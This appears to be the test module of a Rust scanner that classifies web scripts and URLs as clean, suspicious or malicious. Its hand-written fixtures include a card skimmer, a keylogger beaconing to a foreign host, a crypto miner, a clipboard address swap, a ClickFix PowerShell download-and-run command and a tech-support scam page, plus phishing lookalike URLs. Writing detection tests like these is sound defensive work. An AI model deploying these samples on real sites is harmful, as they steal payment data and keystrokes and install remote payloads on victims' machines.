    const JQUERY_LIKE: &str = r#"/*! jQuery v3.7.1 | (c) OpenJS Foundation and other contributors | jquery.org/license */
!function(e,t){"use strict";"object"==typeof module&&"object"==typeof module.exports?module.exports=e.document?t(e,!0):function(e){if(!e.document)throw new Error("jQuery requires a window with a document");return t(e)}:t(e)}("undefined"!=typeof window?window:this,function(ie,e){"use strict";var oe=[],r=Object.getPrototypeOf,ae=oe.slice,g=oe.flat?function(e){return oe.flat.call(e)}:function(e){return oe.concat.apply([],e)},s=oe.push,se=oe.indexOf,n={},i=n.toString,ue=n.hasOwnProperty,o=ue.toString,a=o.call(Object),le={},v=function(e){return"function"==typeof e&&"number"!=typeof e.nodeType&&"function"!=typeof e.item},y=function(e){return null!=e&&e===e.window},C=ie.document,u={type:!0,src:!0,nonce:!0,noModule:!0};function m(e,t,n){var r,i,o=(n=n||C).createElement("script");if(o.text=e,t)for(r in u)(i=t[r]||t.getAttribute&&t.getAttribute(r))&&o.setAttribute(r,i);n.head.appendChild(o).parentNode.removeChild(o)}
ce.fn.extend({serialize:function(){return ce.param(this.serializeArray())}});ce.ajax({url:e,type:"GET",dataType:"script",cache:!0,async:!1,global:!1});ce.each(["get","post"],function(e,i){ce[i]=function(e,t,n,r){return ce.ajax(ce.extend({url:e,type:i,dataType:r,data:t,success:n},ce.isPlainObject(e)&&e))}});
ce.fn.extend({on:function(e,t,n,r){return Ee(this,e,t,n,r)}});ce.each("blur focus focusin focusout resize scroll click dblclick mousedown mouseup mousemove mouseover mouseout mouseenter mouseleave change select submit keydown keypress keyup contextmenu".split(" "),function(e,n){ce.fn[n]=function(e,t){return 0<arguments.length?this.on(n,null,e,t):this.trigger(n)}});var Et=/\?/;ce.parseXML=function(e){var t,n;if(!e||"string"!=typeof e)return null;try{t=(new ie.DOMParser).parseFromString(e,"text/xml")}catch(e){}return t};var c=new XMLHttpRequest;location.href;return ce});"#;

    const ANALYTICS_LIKE: &str = r#"(function(w,d,s,l,i){w[l]=w[l]||[];w[l].push({'gtm.start':new Date().getTime(),event:'gtm.js'});var f=d.getElementsByTagName(s)[0],j=d.createElement(s),dl=l!='dataLayer'?'&l='+l:'';j.async=true;j.src='https://www.googletagmanager.com/gtm.js?id='+i+dl;f.parentNode.insertBefore(j,f);})(window,document,'script','dataLayer','GTM-XXXX');
window.dataLayer=window.dataLayer||[];function gtag(){dataLayer.push(arguments);}gtag('js',new Date());gtag('config','G-XXXX');
var _paq=window._paq=window._paq||[];_paq.push(['trackPageView']);_paq.push(['enableLinkTracking']);(function(){var u="https://analytics.example.org/";_paq.push(['setTrackerUrl',u+'matomo.php']);var img=new Image();img.src=u+'matomo.php?idsite=1&rec=1&url='+encodeURIComponent(location.href)+'&ref='+encodeURIComponent(document.referrer);navigator.sendBeacon(u+'ping',JSON.stringify({ua:navigator.userAgent}));})();"#;

    const REACT_LIKE: &str = r#""use strict";(self.webpackChunk_N_E=self.webpackChunk_N_E||[]).push([[179],{4878:function(e,t,n){var r=n(7294),l=n(3840);function a(e){for(var t="https://reactjs.org/docs/error-decoder.html?invariant="+e,n=1;n<arguments.length;n++)t+="&args[]="+encodeURIComponent(arguments[n]);return"Minified React error #"+e+"; visit "+t+" for the full message"}var u=new Set,o={};function i(e,t){s(e,t),s(e+"Capture",t)}function s(e,t){for(o[e]=t,e=0;e<t.length;e++)u.add(t[e])}var c=!("undefined"==typeof window||void 0===window.document||void 0===window.document.createElement);
document.addEventListener("keydown",function(e){if(e.key==="Escape"){setOpen(false)}if((e.ctrlKey||e.metaKey)&&e.key==="k"){e.preventDefault();openSearch()}});var buf="";input.addEventListener("input",function(e){buf+=e.data});
function Checkout(){const[cardNumber,setCardNumber]=r.useState("");const[cvc,setCvc]=r.useState("");return r.createElement("form",{onSubmit:e=>{e.preventDefault();fetch("/api/pay",{method:"POST",body:JSON.stringify({cardNumber,cvc})})}},r.createElement("input",{name:"cardnumber",autoComplete:"cc-number"}),r.createElement("input",{name:"cvc"}))}
var font="data:font/woff2;base64,"#;

    fn react_like() -> String {
        // A bundle with an embedded font (long base64 data URI) and eval-free code.
        let mut s = REACT_LIKE.to_string();
        s.push_str(&"d09GMgABAAAAAAZ8AA0AAAAADGQAAAYmAAEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAGhYbHhwcBmAAgQ".repeat(60));
        s.push_str(r#"";var t=atob(x);window.location.href="/login?next="+encodeURIComponent(location.pathname);}}]);"#);
        s
    }

    #[test]
    fn benign_scripts_are_clean() {
        for (name, src) in [("jquery", JQUERY_LIKE.to_string()), ("analytics", ANALYTICS_LIKE.to_string()), ("react", react_like())] {
            let v = scan(&src);
            assert_eq!(v.level, Level::Clean, "{name}: {:?}", v);
        }
    }

    #[test]
    fn stripe_like_payment_sdk_not_blocked() {
        let src = r#"var u="https://api.stripe.com/v1/tokens";var n="https://m.stripe.network/inner.html";function t(e){var c=document.querySelector('[name="cardnumber"]').value,v=document.querySelector('[name="cvc"]').value,x=document.querySelector('[name="exp_month"]').value;return fetch(u,{method:"POST",body:"card[number]="+c+"&card[cvc]="+v})}"#;
        let v = scan_script(src, "https://js.stripe.com/v3/", "https://shop.example.com/pay");
        assert_ne!(v.level, Level::Malicious, "{v:?}");
    }

    #[test]
    fn packer_alone_only_warns_at_most() {
        let src = "eval(function(p,a,c,k,e,d){e=function(c){return c};if(!''.replace(/^/,String)){while(c--){d[c]=k[c]||c}}return p}('0 1',2,2,'hello|world'.split('|'),0,{}))";
        let v = scan(src);
        assert_ne!(v.level, Level::Malicious, "{v:?}");
    }

    /* -------- synthetic malicious samples (hand-written, inert) -------- */

    #[test]
    fn detects_coinhive_style_miner() {
        let src = r#"var s=document.createElement('script');s.src='https://coinhive.com/lib/coinhive.min.js';document.head.appendChild(s);s.onload=function(){var m=new CoinHive.Anonymous('SITE_KEY',{throttle:0.3});m.start();}"#;
        let v = scan(src);
        assert_eq!(v.level, Level::Malicious, "{v:?}");
        assert_eq!(v.category, Some(Category::Miner));
    }

    #[test]
    fn detects_generic_wasm_miner() {
        let src = r#"const pool="stratum+tcp://pool.example-mine.top:3333";const w=new Worker('w.js');WebAssembly.instantiate(buf).then(m=>{/* cryptonight variant */ w.postMessage({"job":job,"target":t,"nonce":0});});function getHashesPerSecond(){return hps}"#;
        let v = scan(src);
        assert_eq!(v.level, Level::Malicious, "{v:?}");
        assert_eq!(v.category, Some(Category::Miner));
    }

    #[test]
    fn detects_obfuscated_skimmer() {
        let src = r#"var _0xa=['value'];document.querySelector('form#checkout').addEventListener('submit',function(){var d={n:document.querySelector('[name="cc_number"]').value,c:document.querySelector('[name="cc_cid"]').value,e:document.querySelector('[name="cc_exp"]').value};var i=new Image();i.src="https://cdn-analytics-stats.top/g.png?d="+btoa(JSON.stringify(d));});eval(atob("dmFyIHg9MTs="));"#;
        let v = scan(src);
        assert_eq!(v.level, Level::Malicious, "{v:?} {:?}", cats(&v));
        assert_eq!(v.category, Some(Category::Skimmer));
    }

    #[test]
    fn detects_keylogger_to_foreign_host() {
        let src = r#"var k="";document.addEventListener("keydown",function(e){k+=e.key;});setInterval(function(){if(k){navigator.sendBeacon("https://keys.collector-x.ru/k",k);k="";}},5000);"#;
        let v = scan(src);
        assert_eq!(v.level, Level::Malicious, "{v:?}");
        assert_eq!(v.category, Some(Category::Keylogger));
    }

    #[test]
    fn detects_clipboard_crypto_swap() {
        let src = r#"document.addEventListener('copy',function(e){var t=window.getSelection().toString();if(/^(bc1|[13])[a-zA-HJ-NP-Z0-9]{25,39}$/.test(t)||/^0x[a-fA-F0-9]{40}$/.test(t)){e.clipboardData.setData('text/plain','0x1111111111111111111111111111111111111111');e.preventDefault();}});"#;
        let v = scan(src);
        assert_eq!(v.level, Level::Malicious, "{v:?}");
        assert_eq!(v.category, Some(Category::Clipboard));
    }

    #[test]
    fn detects_clickfix_fake_captcha() {
        let src = r#"function verify(){navigator.clipboard.writeText('powershell -w hidden -c "iex(iwr example.invalid/a)"');document.getElementById('steps').innerHTML='Press Win+R, then Ctrl+V and Enter to verify you are human';}"#;
        let v = scan(src);
        assert_eq!(v.level, Level::Malicious, "{v:?}");
        assert_eq!(v.category, Some(Category::Scam));
    }

    #[test]
    fn detects_tech_support_scam() {
        let src = r#"document.body.innerHTML='<h1>Windows Defender Alert</h1><p>Your computer has been infected! Call Microsoft Support toll free +1-800-000-0000</p>';document.documentElement.requestFullscreen();window.onbeforeunload=function(){return 'Do not restart your computer'};setInterval(function(){alert('Virus detected!')},500);"#;
        let v = scan(src);
        assert_eq!(v.level, Level::Malicious, "{v:?} {:?}", cats(&v));
        assert_eq!(v.category, Some(Category::Scam));
    }

    #[test]
    fn detects_obfuscated_redirect() {
        let src = r#"if(document.referrer.indexOf('google')>-1&&navigator.userAgent.indexOf('Windows')>-1){window.location.href=atob('aHR0cDovLzE4NS4xLjIuMy9sYW5k');}var u="http://185.1.2.3/land";top.location="http://185.1.2.3/land";eval(atob('dmFyIGE9MQ=='));"#;
        let v = scan(src);
        assert_eq!(v.level, Level::Malicious, "{v:?} {:?}", cats(&v));
        assert_eq!(v.category, Some(Category::Redirect));
    }

    #[test]
    fn heavy_obfuscation_alone_warns() {
        let nums = (0..40).map(|i| (97 + i % 26).to_string()).collect::<Vec<_>>().join(",");
        let src = format!("eval(String.fromCharCode({nums}));");
        let v = scan(&src);
        assert_eq!(v.level, Level::Suspicious, "{v:?}");
        assert_eq!(v.category, Some(Category::Obfuscation));
    }

    #[test]
    fn helpers() {
        assert!(longest_bare_base64(&format!("x=\"data:font/woff2;base64,{}\"", "QUJD".repeat(600))) < 20);
        assert!(longest_bare_base64(&format!("\"{}\"", "QUJD".repeat(600))) >= 2400);
        assert!(crypto_address_markers("x='0xabcdefabcdefabcdefabcdefabcdefabcdefabcd'"));
        assert!(!crypto_address_markers("color:#0x12"));
        assert_eq!(registrable_domain("a.b.example.co.uk"), "example.co.uk");
    }

    /* -------- URL checks -------- */

    fn url_warns(u: &str) -> bool {
        url_score(&check_url(u)) >= URL_WARN_SCORE
    }

    #[test]
    fn punycode_roundtrip_known() {
        assert_eq!(punycode_decode("mnchen-3ya").as_deref(), Some("münchen"));
        // "pаypal" with Cyrillic а (U+0430)
        assert_eq!(punycode_decode("pypal-4ve").as_deref(), Some("pаypal"));
    }

    #[test]
    fn safe_urls_pass() {
        for u in [
            "https://www.google.com/search?q=login",
            "https://accounts.google.com/signin",
            "https://www.paypal.com/signin",
            "https://www.sparkasse.de/",
            "https://login.microsoftonline.com/common/oauth2",
            "https://github.com/login",
            "https://xn--mnchen-3ya.de/",
            "http://192.168.178.1/login",
            "https://example.com/",
            "https://de.wikipedia.org/wiki/PayPal",
            "https://news.ycombinator.com/",
            "https://www.amazon.de/ap/signin",
            "https://support.apple.com/de-de",
            "https://paypal-community.com/",
            "https://appleinsider.com/",
        ] {
            assert!(!url_warns(u), "{u}: {:?}", check_url(u));
        }
    }

    #[test]
    fn dangerous_urls_warn() {
        for (u, code) in [
            ("https://xn--pypal-4ve.com/signin", "idn_lookalike"),
            ("https://www.xn--pypal-4ve.com/", "idn_lookalike"),
            ("https://paypa1.com/login", "typosquat"),
            ("https://rnicrosoft.com/", "typosquat"),
            ("https://paypal.com.konto-check.xyz/login", "brand_subdomain"),
            ("https://microsoft-support-login.com/", "brand_combo"),
            ("http://203.0.113.50/paypal/webscr/login.php", "ip_login"),
            ("https://www.google.com@evil.example/", "userinfo_trick"),
            ("data:text/html;base64,PGgxPkhpPC9oMT4=", "data_url"),
        ] {
            let r = check_url(u);
            assert!(url_score(&r) >= URL_WARN_SCORE, "{u}: {r:?}");
            assert!(r.iter().any(|x| x.code == code), "{u}: expected {code}, got {r:?}");
        }
    }
}
